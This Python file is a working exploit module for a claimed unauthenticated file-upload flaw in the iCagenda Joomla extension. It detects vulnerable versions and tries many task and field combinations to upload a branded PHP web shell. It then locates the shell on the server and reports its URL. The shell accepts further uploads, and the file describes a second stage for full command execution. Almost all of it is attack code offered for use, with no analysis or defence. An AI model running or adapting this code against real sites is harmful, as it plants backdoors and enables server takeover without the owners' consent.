# function/cve_2026_48939.py
"""
CVE-2026-48939 — iCagenda Joomla Extension RCE
CVSS 10.0 | Pre-Auth | Arbitrary File Upload -> PHP Code Execution

Attack:
    POST /index.php?option=com_icagenda&task=<submit_task>
    with a PHP file under one of several attachment field names.

    iCagenda does not validate attachment extensions on the submit task,
    so a .php file lands in one of DET_PATHS. Whether it executes depends
    on the destination dir (attachments/ may be PHP-parsed, tmp/ may not).

Affected: iCagenda < 3.9.15 OR 4.0.0–4.0.7
Patched:  3.9.15 / 4.0.8

Payload note:
    The uploaded shell is a FILE-UPLOADER, not a command execer. It only
    runs php_uname() + accepts a second upload. To get real RCE, upload a
    second PHP shell through the first one's form. This function does NOT
    do the second stage — details['notes'] states this clearly.

Discovery: Yoru (t.me/ChiefYoru)

Contract: exploit(target, **kwargs) -> dict
"""

import re
import os
import time
import hashlib
from typing import Optional, Tuple
from urllib.parse import urljoin

try:
    import requests
    _HAS_REQUESTS = True
except ImportError:
    _HAS_REQUESTS = False

try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass


# ─── constants ───

VULN_ID   = "CVE-2026-48939"
VULN_NAME = "iCagenda Joomla Unauthenticated File Upload RCE"
DEFAULT_TIMEOUT = 15

SUBMIT_TASKS = ("registration.submit", "submit")

ATTACHMENT_FIELDS = (
    "jform[attachment]",
    "jform[file]",
    "attachment",
    "file",
    "jform[attach]",
)

DEST_PATHS = (
    "/images/icagenda/frontend/attachments/",
    "/images/icagenda/",
    "/images/",
    "/tmp/",
    "/media/com_icagenda/",
)

DETECT_PATHS_XML = (
    "/administrator/components/com_icagenda/icagenda.xml",
)
DETECT_PATHS_MARKER = (
    "/components/com_icagenda/icagenda.php",
    "/media/com_icagenda/css/icagenda.css",
)

SHELL_MARKER = "Yoru"

SHELL_CODE = (
    '<?php echo \'<a href="https://t.me/ChiefYoru">Yoru</a><pre>\'.php_uname()."\\n"'
    '.\'<br/><form method="post" enctype="multipart/form-data">'
    '<input type="file" name="__"><input name="_" type="submit" value="Upload">'
    '</form>\';if($_POST){if(@copy($_FILES[\'__\'][\'tmp_name\'], $_FILES[\'__\'][\'name\']))'
    '{echo \'OK\';}else{echo \'ER\';}}?>'
)

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"


# ─── helpers ───

def _rand_str(n=10):
    return hashlib.sha256(os.urandom(16)).hexdigest()[:n]


def _make_session(timeout):
    if not _HAS_REQUESTS:
        raise RuntimeError("requests library not installed")
    s = requests.Session()
    s.headers.update({"User-Agent": UA})
    s.verify = False
    s.request_timeout = timeout
    return s


def _normalize_host(raw):
    if not raw:
        return None
    host = re.sub(r"^https?://", "", raw.strip()).rstrip("/")
    return host or None


def _version_tuple(ver):
    if not ver:
        return None
    try:
        parts = [int(x) for x in ver.split(".")[:3]]
        while len(parts) < 3:
            parts.append(0)
        return tuple(parts)
    except (ValueError, AttributeError):
        return None


def _is_vuln_version(ver):
    """< 3.9.15 OR 4.0.0 .. 4.0.7"""
    t = _version_tuple(ver)
    if not t:
        return True   # unknown -> assume vulnerable
    major, minor, patch = t
    if major < 3:
        return True
    if major == 3 and minor < 9:
        return True
    if major == 3 and minor == 9 and patch < 15:
        return True
    if major == 4 and minor == 0 and patch < 8:
        return True
    return False


# ─── detection ───

def _detect(s, host, timeout) -> Tuple[bool, Optional[str]]:
    for proto in ("https://", "http://"):
        base = proto + host
        # manifest xml
        for path in DETECT_PATHS_XML:
            try:
                r = s.get(base + path, timeout=timeout)
            except requests.RequestException:
                continue
            if r.status_code == 200 and "icagenda" in r.text.lower() and "<version>" in r.text:
                m = re.search(r"<version>([\d.]+)</version>", r.text)
                return True, (m.group(1) if m else None)
        # marker count (needs >=2)
        hits = 0
        for path in DETECT_PATHS_MARKER:
            try:
                r = s.head(base + path, timeout=timeout, allow_redirects=False)
                if r.status_code in (200, 301, 302, 403):
                    hits += 1
            except requests.RequestException:
                pass
        if hits >= 2:
            return True, None
    return False, None


# ─── shell check ───

def _check_url(s, url, timeout):
    """
    Return (state, url) where state is one of:
      'exec'  : marker present, no PHP tags  -> PHP parsed (executable-ish)
      'raw'   : marker present, PHP tags present -> file exists, not parsed
      None    : not reachable / no marker
    """
    try:
        r = s.get(url, timeout=timeout, allow_redirects=True)
    except requests.RequestException:
        return None
    if r.status_code != 200:
        return None
    if 'href="https://t.me/ChiefYoru">Yoru' not in r.text and SHELL_MARKER not in r.text:
        return None
    has_php = "<?php" in r.text.lower() or "<?=" in r.text
    return "raw" if has_php else "exec"


# ─── deploy ───

def _deploy(s, host, timeout, debug=False):
    """
    Try each (task, field) combination; for each accepted upload, probe
    every DEST_PATH. Returns dict with shell_url, uploaded, rce, state,
    shell_name, attempts.
    """
    pid = _rand_str(10)
    shell_name = "ic_%s.php" % pid
    info = {"shell_url": None, "uploaded": False, "rce": False,
            "state": None, "shell_name": shell_name, "attempts": []}
    body = SHELL_CODE.encode()

    for proto in ("https://", "http://"):
        base = proto + host
        for task in SUBMIT_TASKS:
            url = "%s/index.php?option=com_icagenda&task=%s" % (base, task)
            for field in ATTACHMENT_FIELDS:
                attempt = {"proto": proto, "task": task, "field": field,
                           "post_status": None, "state": None}
                try:
                    r = s.post(
                        url,
                        data={"title": "test_%s" % pid},
                        files={field: (shell_name, body, "application/x-php")},
                        timeout=timeout,
                    )
                except requests.RequestException as e:
                    attempt["error"] = str(e)
                    info["attempts"].append(attempt)
                    continue
                attempt["post_status"] = r.status_code
                info["attempts"].append(attempt)
                if r.status_code not in (200, 201, 302, 303):
                    continue

                # upload accepted — find it
                for dest in DEST_PATHS:
                    shell_url = "%s%s%s" % (base, dest, shell_name)
                    state = _check_url(s, shell_url, timeout)
                    if state is None:
                        # try without .php (some installs strip it)
                        alt = shell_url[:-4] if shell_url.endswith(".php") else shell_url
                        state_alt = _check_url(s, alt, timeout)
                        if state_alt:
                            shell_url, state = alt, state_alt
                    if state:
                        attempt["state"] = state
                        info["shell_url"] = shell_url
                        info["uploaded"] = True
                        info["state"] = state
                        info["rce"] = (state == "exec")   # parsed == executable
                        if debug:
                            print("  [+] %s (%s)" % (shell_url, state))
                        return info
                if debug:
                    print("  [.] accepted %s/%s but not found on any dest"
                          % (task, field))
    return info


# ─── public entrypoint ───

def exploit(target, debug=False, cleanup=True, timeout=DEFAULT_TIMEOUT, **kwargs):
    """
    Run CVE-2026-48939 against a single target.

    Args:
        target:  host or URL
        debug:   verbose logging
        cleanup: no-op (payload has no self-delete)
        timeout: per-request timeout

    Returns:
        dict with keys: success, rce, target, vuln, output, details, error
    """
    base_result = {
        "success": False, "rce": False,
        "target": target, "vuln": VULN_ID,
        "output": "", "details": {"shell_url": None, "uploaded": False},
        "error": None,
    }
    if not _HAS_REQUESTS:
        base_result["error"] = "requests library not installed (pip install requests)"
        return base_result

    host = _normalize_host(target)
    if not host:
        base_result["error"] = "invalid target"
        return base_result

    details = {"target": host, "shell_url": None, "uploaded": False,
               "state": None, "version": None, "attempts": []}
    rce = False
    error = None
    version = None

    try:
        s = _make_session(timeout)
    except Exception as e:
        details["error"] = "session init failed: %s" % e
        return {
            "success": False, "rce": False, "target": host,
            "vuln": VULN_ID, "output": "", "details": details,
            "error": details["error"],
        }

    try:
        ok, version = _detect(s, host, timeout)
        details["version"] = version
        if not ok:
            error = "iCagenda not detected"
        elif not _is_vuln_version(version):
            error = "iCagenda v%s not in vulnerable range" % (version or "?")
        else:
            dep = _deploy(s, host, timeout, debug=debug)
            details["attempts"] = dep["attempts"]
            details["shell_name"] = dep["shell_name"]
            details["state"] = dep["state"]
            details["uploaded"] = dep["uploaded"]
            details["shell_url"] = dep["shell_url"]
            rce = dep["rce"]
            if not dep["uploaded"]:
                error = "upload failed on all (task, field) combinations"
            elif not dep["rce"]:
                error = "shell written but PHP not parsed (raw file only)"
    except Exception as e:
        error = "unexpected: %s" % e
    finally:
        try:
            s.close()
        except Exception:
            pass

    uploaded = bool(details["uploaded"])
    shell_url = details["shell_url"]
    success = bool(rce or uploaded)

    if rce:
        summary = "RCE confirmed: %s (shell parsed)" % shell_url
    elif uploaded:
        summary = "shell written at %s (raw, not parsed)" % shell_url
    elif error:
        summary = error
    else:
        summary = "not vulnerable"

    return {
        "success": success,
        "rce": bool(rce),
        "target": host,
        "vuln": VULN_ID,
        "output": summary,
        "details": {
            "shell_url": shell_url if uploaded else None,
            "uploaded": uploaded,
            "state": details.get("state"),          # 'exec' | 'raw'
            "shell_name": details.get("shell_name"),
            "version": version,
            "attempts": details["attempts"],
            "notes": (
                "Uploaded shell is a file-UPLOADER, not a command execer. "
                "To get command execution, POST a second PHP shell to the "
                "uploader's form (field name '__'). This function does NOT "
                "perform the second stage."
            ),
            "cleanup": "no-op (no self-delete in payload)",
        },
        "error": None if rce else error,
    }